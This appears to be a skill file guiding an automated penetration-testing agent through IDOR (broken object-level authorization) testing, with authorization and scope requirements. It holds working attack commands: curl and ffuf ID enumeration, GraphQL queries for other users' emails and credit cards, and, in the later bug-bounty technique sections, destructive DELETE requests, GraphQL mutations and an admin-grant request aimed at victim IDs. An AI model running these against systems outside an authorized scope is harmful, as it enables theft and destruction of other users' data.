---
skill_id: skill.family.idor
name: IDOR — Referência Direta Insegura a Objeto
version: 1.1.0
category: vulnerability_testing
family_id: idor
phase_ids:
- P03
- P04
- P13
- P16
- P19
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: medium
noise_level: medium
requires_authorization: true
required_tools:
- bl-test
- nuclei-idor
optional_tools:
- curl
- chromium-capture
fallback_tools:
- curl
- chromium-capture
evidence_required:
- request_response_pair
- validation_signal
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
legacy_skill_ids:
- skill.idor_object_authorization
aliases:
- idor
- insecure direct object
- object level authorization
- cross-tenant
- undocumented api idor
source_report_ids: []
changelog:
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica idor (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

IDOR — Referência Direta Insegura a Objeto — Acesso a objeto de outro usuário (id trocado) retorna 200 com dado de terceiro, com atribuição de objeto por identidade.

Família canônica `idor` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.idor_object_authorization`.

# When To Use

- Fase(s) primária(s): P13, P19
- Fases relacionadas: P03, P04, P13, P16, P19
- Gatilhos/aliases: idor, insecure direct object, object level authorization, cross-tenant, undocumented api idor

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `bl-test`, `nuclei-idor`

# Execution Strategy

1. id incremental/guid: trocar id do objeto mantendo a sessão do usuário A
2. parâmetros alternativos: user_id no body/query mesmo quando a URL não tem id
3. GraphQL: node(id) / query por id global com sessão de outro usuário

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| nuclei-idor | templates IDOR | stage 1 |
| bl-test | par cross-identity com object_attribution | stage 2 |

# Payload Candidates

- Ver técnicas manuais acima; probes ativos usam payloads do pack operacional.

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: resposta 200 do objeto de B com sessão de A + object_attribution=observed_per_identity
- weak: 200 sem provar que o objeto pertence a outra identidade

Política de evidência: idor: endpoint compartilhado sem atribuição por identidade = hypothesis

# Validation Logic

- **Sinal de confirmação**: Acesso a objeto de outro usuário (id trocado) retorna 200 com dado de terceiro, com atribuição de objeto por identidade.
- **Método seguro**: Comparar resposta entre duas identidades autorizadas sobre objetos distintos — somente leitura.
- **Ferramentas de confirmação**: `nuclei-idor`, `bl-test`, `curl`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.idor": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "idor"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.idor_object_authorization) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.idor_object_authorization — IDOR Object-Level Authorization Testing

> Fonte: `skills/vulnerability_testing/idor_object_authorization.md` (superseded_by skill.family.idor)

### Objective

Validate whether object identifiers can be accessed across authorization boundaries using controlled accounts and non-destructive requests. IDOR (Insecure Direct Object Reference) / BOLA (Broken Object-Level Authorization) occurs when the server does not verify that the requesting user owns or is authorized to access the referenced object.

### When To Use

Use when endpoints contain parameters that reference objects — identified through **response size/content fuzzing**, not only by inspecting known IDs. IDOR is often discovered by:
- Fuzzing numeric or UUID-like parameters and comparing response **size and content** against the baseline.
- Observing that a response with a different ID has the same size/shape as a legitimate response (indicating the server returned data rather than an error).
- Running a diff between the baseline response and the fuzzed response to see if different user data appears.

Specific signals to look for:
- URL path segments that look like IDs (`/api/users/FUZZ`, `/api/orders/FUZZ`)
- Query parameters: `id=`, `user_id=`, `account_id=`, `object_id=`
- POST/PUT body fields: `{"order_id": "FUZZ"}`, `{"report_id": "FUZZ"}`
- GraphQL variables: `{"id": "FUZZ"}`, `{"userId": "FUZZ"}`
- Header-based: `X-User-Id: FUZZ`

### Preconditions

- At least two authorized test accounts (Account A owns object A; Account B should NOT be able to access object A).
- The target endpoint and object IDs are in scope.
- Testing is read-only or uses only disposable/reversible objects.

### Offensive Reasoning

- O que essa descoberta pode permitir? Unauthorized data access or action execution across user boundaries.
- Isso pode gerar pivo? Yes, object access may reveal tokens, API keys or internal IDs leading to further access.
- Isso pode expor credenciais? It can expose credential-like data if objects contain secrets.
- Isso pode aumentar superficie? Yes, it reveals authorization boundaries and related endpoints.
- Isso pode virar attack path? Yes, IDOR can chain to data exposure, privilege escalation, or mass account compromise.

Common HackerOne patterns (TOPIDOR):
- Numeric ID increment: `GET /api/orders/1001` returns account B's order when authenticated as account A.
- UUID-based IDOR: Even GUIDs are predictable or can be obtained via API search/export endpoints.
- GraphQL IDOR: `query { user(id: "OTHER_USER_ID") { email, creditCard } }` returns unauthorized data.
- Photo/file IDOR: Direct URL to `/media/private/USER_ID/photo.jpg` accessible without ownership check.
- Deleted content IDOR: Object is soft-deleted but the API still serves it if the ID is guessed.
- Mass ATO via IDOR: API that lists all sessions/tokens for a user_id accepts any user_id.

### Execution Strategy

**Phase 1 — Discover valid object IDs via fuzzing (response size comparison):**

The key insight: you do NOT need to know valid IDs in advance. You fuzz the parameter and compare response sizes. A valid ID typically returns a response of predictable size (200 with data), while an invalid ID returns a short error (404). Once you identify valid IDs that belong to OTHER users, that's an IDOR candidate.

```bash
### Step 1: Establish baseline — size of "not found" response (invalid ID)
BASELINE_SIZE=$(curl -s "https://target.com/api/orders/99999999999" \
  -H "Authorization: Bearer TOKEN_ACCOUNT_B" \
  -w "%{size_download}" -o /dev/null)
echo "Baseline (not found) size: $BASELINE_SIZE bytes"

### Step 2: Fuzz numeric IDs — compare response sizes to baseline
### A response significantly LARGER than baseline likely contains data
for id in $(seq 1000 1100); do
  size=$(curl -s "https://target.com/api/orders/$id" \
    -H "Authorization: Bearer TOKEN_ACCOUNT_B" \
    -w "%{size_download}" -o /dev/null)
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://target.com/api/orders/$id" \
    -H "Authorization: Bearer TOKEN_ACCOUNT_B")
  # Flag IDs where: size != baseline AND status == 200
  if [ "$status" = "200" ] && [ "$size" -ne "$BASELINE_SIZE" ]; then
    echo "POTENTIAL IDOR: id=$id status=$status size=${size}b (baseline=${BASELINE_SIZE}b)"
  fi
done

### Step 3: With ffuf — faster fuzzing with response size filtering
ffuf -u "https://target.com/api/orders/FUZZ" \
  -H "Authorization: Bearer TOKEN_ACCOUNT_B" \
  -w /usr/share/seclists/Fuzzing/4-digits-0009-9999.txt \
  -fs "$BASELINE_SIZE" \
  -mc 200 \
  -o ffuf_idor_results.json
### -fs filters OUT responses matching baseline size → only shows hits with DATA
```

**Phase 2 — Confirm IDOR via diff comparison:**

Once a candidate ID is found (different size than baseline):

```bash
### Step 1: Capture Account A's object access (the legitimate owner)
curl -s "https://target.com/api/orders/CANDIDATE_ID" \
  -H "Authorization: Bearer TOKEN_ACCOUNT_A" \
  | python3 -m json.tool > account_a_baseline.json

### Step 2: Account B accesses Account A's object
curl -s "https://target.com/api/orders/CANDIDATE_ID" \
  -H "Authorization: Bearer TOKEN_ACCOUNT_B" \
  | python3 -m json.tool > account_b_idor_attempt.json

### Step 3: DIFF the responses — look for Account A's specific data
diff account_a_baseline.json account_b_idor_attempt.json
### If identical or contains Account A's email/name/amount: IDOR confirmed

### Step 4: Check for unique Account A fields in Account B's response
grep -i "account_a_email\|account_a_name" account_b_idor_attempt.json

### Step 5: Negative control — invalid/random ID
curl -s "https://target.com/api/orders/INVALID_ID_99999999" \
  -H "Authorization: Bearer TOKEN_ACCOUNT_B" \
  | tee negative_control.json
### Should return 404 or empty/error — confirms the API does enforce something
```

**Phase 3 — Response content analysis:**

```bash
### For JSON APIs: extract key fields and compare
echo "=== Account A's response ==="
curl -s "https://target.com/api/orders/CANDIDATE_ID" \
  -H "Authorization: Bearer TOKEN_ACCOUNT_A" \
  | jq '{owner_email: .user.email, order_total: .total, order_id: .id}'

echo "=== Account B accessing Account A's ID ==="
curl -s "https://target.com/api/orders/CANDIDATE_ID" \
  -H "Authorization: Bearer TOKEN_ACCOUNT_B" \
  | jq '{owner_email: .user.email, order_total: .total, order_id: .id}'

### If both responses show the SAME owner_email (Account A's email): IDOR confirmed
```

**GraphQL IDOR testing:**
```bash
### Account A's GraphQL query
curl -s "https://target.com/graphql" \
  -H "Authorization: Bearer TOKEN_ACCOUNT_A" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ user(id: \"ACCOUNT_A_ID\") { email creditCard } }"}' \
  | tee graphql_a_baseline.txt

### Account B attempts Account A's ID
curl -s "https://target.com/graphql" \
  -H "Authorization: Bearer TOKEN_ACCOUNT_B" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ user(id: \"ACCOUNT_A_ID\") { email creditCard } }"}' \
  | tee graphql_b_idor.txt
```

**HTTP method switching (bypass write-protection):**
```bash
### If DELETE is blocked for Account B on Account A's resource:
curl -s -X DELETE "https://target.com/api/resources/A_RESOURCE_ID" \
  -H "Authorization: Bearer TOKEN_ACCOUNT_B"
### If still blocked, try:
curl -s -X POST "https://target.com/api/resources/A_RESOURCE_ID/delete" \
  -H "Authorization: Bearer TOKEN_ACCOUNT_B"
```

### Tool Mapping

- curl: controlled request and response capture.
- manual_http_probe: fallback when custom session handling is required (OAuth tokens, complex auth flows).

### Payload Candidates

**Fuzzing strategy by ID type:**

Numeric IDs — fuzz a range:
```
ffuf -w <(seq 1 9999) → look for responses with size != baseline
seclists: /Fuzzing/4-digits-0009-9999.txt
seclists: /Fuzzing/6-digits-000000-999999.txt
```

UUID-based IDs — look for leaked UUIDs first:
- Check API responses, export files, shared links, email links, `X-Request-ID` headers.
- If UUIDs are v4 (random), fuzzing is impractical — focus on known IDs from application features.
- Some apps use UUIDs from MongoDB ObjectID (timestamp-predictable).

**Comparison methodology (the key technique):**
```bash
### Record baseline response SIZE for invalid ID
BASELINE=$(curl -s -w "%{size_download}" -o /dev/null \
  "https://target.com/api/resource/INVALID_99999" \
  -H "Authorization: Bearer TOKEN_ACCOUNT_B")

### Fuzz and flag responses with different size
ffuf -u "https://target.com/api/resource/FUZZ" \
  -H "Authorization: Bearer TOKEN_ACCOUNT_B" \
  -w WORDLIST \
  -fs $BASELINE \   # filter out responses matching invalid-ID size
  -mc all           # show all status codes

### A response with size != BASELINE and status == 200 is a candidate IDOR
```

**Tenant/organization substitution:**
- Replace `org_id=123` with `org_id=124` in API requests.
- Check `X-Org-Id`, `X-Tenant-Id`, `X-Account-Id` headers.

**GraphQL object ID substitution:**
- Replace `id: "MY_USER_ID"` with another user's ID.
- Check `__typename` in response to identify object type and ownership fields.

**Indirect IDOR via body reference:**
- `{"invoice_id": "OTHER_INVOICE_ID"}` — replace body reference ID.
- `{"assigned_to": "OTHER_USER_ID"}` — check if you can reassign to another user's ID.

### MCP Execution Requirements

Compile a Tool Plan for `curl` through MCP with request/response evidence enabled. Evidence must include both Account A (owner) and Account B (non-owner) requests/responses.

### Expected Evidence

For each validation attempt:

- `fuzzing_methodology`: how IDs were discovered — response size comparison, ffuf wordlist, or known-ID swap. Include the baseline size and the threshold used to flag candidates.
- `account_a_baseline_request`: exact curl command, URL, auth token and response showing Account A's data.
- `account_b_idor_request`: exact curl command with Account B's token but Account A's object ID (found via fuzzing or known swap).
- `account_b_idor_response`: response body — if it contains Account A's data fields, IDOR is confirmed.
- `response_size_comparison`: baseline size (invalid ID) vs. IDOR candidate size — shows that the different size indicates data was returned.
- `diff_output`: `diff account_a_baseline.json account_b_idor_attempt.json` output showing field-level comparison.
- `negative_control_request_response`: Account B with invalid ID, showing 404/403 confirming the API does check something.
- `data_sensitivity`: what data class was exposed (PII, payment, health, credentials, etc.).

**HOW to confirm IDOR in the response:**
- Response size differs from the baseline (invalid ID) size → data was returned instead of an error.
- `diff` shows the same fields populated (email, name, order_total) across Account A's response and Account B's IDOR attempt.
- Account A's specific unique values (email, phone, amount) appear in Account B's response.
- Response status is 200 (not 403 "forbidden" or 404 "not found").
- NOT a false positive: confirm the data belongs to Account A (not generic default/empty data).

### Validation Logic

**HOW to validate — step by step:**

1. **Confirm Account A's object is accessible by Account A**: baseline_request returns 200 with Account A's data.
2. **Confirm Account B's own objects work**: Account B can access its OWN objects (proves Account B's auth is valid).
3. **Test Account B on Account A's object**: Send the IDOR request.
4. **Compare response to Account A's baseline**: If the fields match Account A's data, IDOR is validated.
5. **Confirm negative control fails differently**: Invalid ID should give 404, not 403. If invalid ID also gives 200, the endpoint may serve default data — document this nuance.

Status decisions:
- `validated`: Account B's request returns Account A's specific data (matching fields: email, name, amounts, etc.) with status 200. Requires diff evidence.
- `partial`: Account B's request returns 200 with a response body but it's empty or generic — possible IDOR but insufficient field-level evidence.
- `inconclusive`: Account B receives 403 or 401; server enforces authorization correctly.
- `blocked`: No second account available, object IDs cannot be identified, or testing would exceed approved scope.

### Retry Strategy

If initial fuzzing finds no candidates:
- Widen the numeric range (start from 1 instead of 1000; try 5-digit range).
- Lower the size-difference threshold (some IDORs return only slightly more data than the "not found" response).
- Try UUID-based IDs from shared links, export features, or API responses.
- Try alphanumeric slugs from URL discovery phase.
- Check POST body and header-based IDs (not only URL path parameters).
- Check if creating a resource with Account A gives you its ID, then test with Account B.
- Objects shared between Account A and Account B: does sharing remove the auth check entirely?

Do not brute force more than 1000 IDs without explicit scope authorization for enumeration.

#### reddelexc Techniques (2.1.0)

##### Cross-Tenant / Cross-Organization Boundary Bypass
1. Register two accounts in DIFFERENT organizations/tenants.
2. Copy a resource ID (document, project, ticket) from Org A.
3. Access it from Org B's authenticated session — confirm tenant isolation failure.
```bash
### Tenant A creates resource, captures ID
RESOURCE_ID=$(curl -sS -H "Authorization: Bearer $TOKEN_A"   https://api.target.com/orgs/orgA/documents | jq -r '.[0].id')
### Tenant B accesses Tenant A's resource
curl -sS -H "Authorization: Bearer $TOKEN_B"   "https://api.target.com/orgs/orgB/documents/$RESOURCE_ID"
```

##### Undocumented Internal API Endpoint IDOR
Apps often expose `/internal/`, `/admin/api/`, `/backstage/` endpoints without proper docs or auth.
- Crawl JS files for endpoint references: `grep -oP '(?<=fetch\()["'][^"''']+' app.js`
- Common undocumented paths: `/api/v1/admin/users/`, `/api/internal/accounts/`
- These frequently lack authorization checks because "only internal tools use them."

##### GraphQL Mutations for Destructive IDOR
Beyond read-only, mutations can delete/modify other users' objects:
```graphql
mutation { DeleteProfileImages(userId: "victim_user_id") }
mutation { CreateOrUpdateHackerCertification(userId: "victim_id", cert: "fake_cert") }
```
Capture the mutation from legit use on your own account, then substitute a different user's ID.

#### codebygk Techniques (3.0.0)

##### Private Objects via Project Import (GitLab — $20,000 each)
Bulk import/export features often bypass object-level authorization:
```bash
### Step 1: create project A (attacker owns) with objects (issues, milestones, etc.)
### Step 2: export project A via export API
curl -s -X POST "https://target.com/api/v4/projects/ATTACKER_PROJECT_ID/export" \
  -H "PRIVATE-TOKEN: $ATTACKER_TOKEN"
### Step 3: download export archive, modify exported JSON to reference victim project IDs
### Step 4: import modified archive into new project
curl -s -X POST "https://target.com/api/v4/projects/import" \
  -H "PRIVATE-TOKEN: $ATTACKER_TOKEN" \
  -F "path=test-import" -F "file=@modified_export.tar.gz"
### If private objects from victim project appear in import → IDOR via import
### GitLab affected: private issue content and design attachments leaked
```

##### Delete Anyone's Content (Content Spotlight — $15,000)
Destructive operations on user-generated content often have weak authorization:
```bash
### Step 1: identify content deletion endpoints
### Content spotlight / profile feature endpoints via API
curl -s "https://target.com/api/v1/users/VICTIM_ID/content" \
  -H "Authorization: Bearer $ATTACKER_TOKEN"
### Step 2: attempt delete/modify with attacker token and victim content ID
curl -s -X DELETE "https://target.com/api/v1/content/VICTIM_CONTENT_ID" \
  -H "Authorization: Bearer $ATTACKER_TOKEN"
### 200/204 with victim's content ID = IDOR on destructive action
```

##### PayPal Secondary User Authorization Bypass ($10,500)
Multi-user/team account features have complex permission models:
```bash
### Pattern: secondary user on team account can access primary user's resources
### Step 1: create team/business account with secondary user (attacker-controlled)
### Step 2: as secondary user, attempt operations restricted to primary
curl -s -X POST "https://target.com/api/team/add-user" \
  -H "Authorization: Bearer $SECONDARY_TOKEN" \
  -d '{"user_id":"VICTIM_PRIMARY_ID","role":"admin"}'
### Or: access payment methods, transfer funds using secondary session
### PayPal: secondary user could add unauthorized users to business account
```

### Chaining Opportunities

- IDOR to data exposure (PII, payment, health records).
- IDOR to token/API key exposure.
- IDOR to privilege escalation (access admin objects).
- IDOR to account takeover (access password reset tokens, OAuth codes, session tokens).
- GraphQL IDOR to mass data extraction.

### False Positive Controls

- Compare Account A (owner) vs Account B (non-owner) — both must have valid sessions.
- Include invalid object negative control showing 404.
- Confirm object ownership: Account A's data has Account A's specific fields (unique email, specific amounts).
- Avoid inferring IDOR from status code alone — check response body fields.

### Post-Execution Updates

Update offensive_state, cross_phase_memory, hypothesis_engine, attack_path_engine and phase_ledger.

### Extension: Parent-Child Endpoint Authorization Inheritance Gap

A distinct root cause from id-fuzzing: an API sometimes enforces a tenant-
exclusivity or ownership check on a **parent** resource, but a **child**
endpoint nested under it (or reached via a different path referencing the
same underlying entity) skips the check entirely, trusting that "you
wouldn't know the child's id unless you were authorized" — an assumption
that fails whenever the child id is discoverable elsewhere (an ingested
OpenAPI spec, a sibling response field, a predictable derivation from the
parent id).

1. Map parent/child endpoint **pairs** that reference the same entity, not
   just single endpoints — e.g. `GET /pricing-group/:groupId/tables` (parent,
   exclusivity enforced) vs `GET /products/:productId/billing` (child,
   references a billing config tied to the same tenant boundary). Look for
   this in an ingested OpenAPI spec by grepping for endpoints under a
   shared resource family with inconsistent auth middleware/guard names.
2. Call the child endpoint directly with only the low-privileged identity's
   normal session — do not swap any id belonging to another tenant yet, just
   see what the *caller's own* accessible child object returns.
3. Check the response for **internal infrastructure disclosure**, not just
   cross-tenant data: internal hostnames, internal-only API base URLs,
   scheduling/cron metadata, or other operational details that a low-role
   caller (`member`) should not receive even for their own tenant's object.
   This class of leak is provable with a single request — no second
   identity or object-id swap needed, unlike classic IDOR.
4. If a second identity/tenant is available, additionally try substituting
   the child id with another tenant's (per the main workflow above) to check
   whether the missing check is also a full cross-tenant IDOR, not just an
   over-disclosure to the object's own legitimate owner.

#### Extension Changelog

- 2026-08-05: Added after a live re-validation where a `GET
  /products/:productId/billing` endpoint (child of a pricing-group resource
  that did enforce tenant exclusivity) returned an internal-only hostname
  and cron scheduling metadata to a plain `member`-role caller for their own
  product — confirmed with a single authenticated request, no id-swap
  required.

#### Changelog

##### 3.0.0
- Source: codebygk/hackerone-bug-bounty-reports
- Change type: technique_enrichment
- Added: Private objects via project import IDOR (GitLab $20k×2), destructive content deletion IDOR ($15k), PayPal secondary user authorization bypass ($10.5k).
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.1.0
- Source: reddelexc/hackerone-reports
- Change type: technique_enrichment
- Added: cross-tenant bypass pattern, undocumented internal API IDOR, destructive GraphQL mutations from reddelexc TOPIDOR.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: major_improvement
- Added learning: GraphQL IDOR, HTTP method switching, photo/file IDOR, mass ATO patterns from TOPIDOR.
- Added: HOW-TO step-by-step validation, exact curl commands, HOW to find object IDs, HOW to confirm in response.
- Added: data sensitivity classification, GraphQL-specific payloads.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z

##### 1.0.0
- Source: manual-seed-idor-001
- Change type: initial_skill
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
